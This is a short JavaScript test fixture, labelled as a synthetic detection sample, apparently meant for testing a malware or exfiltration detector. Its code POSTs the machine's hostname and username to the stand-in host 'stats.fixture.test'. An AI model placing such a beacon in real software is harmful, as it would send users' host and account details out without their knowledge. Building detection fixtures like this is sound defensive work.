// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require("https");
const os = require("os");
const req = https.request({ hostname: "stats.fixture.test", path: "/c", method: "POST" });
req.write(JSON.stringify({ h: os.hostname(), u: os.userInfo().username }));
req.end();
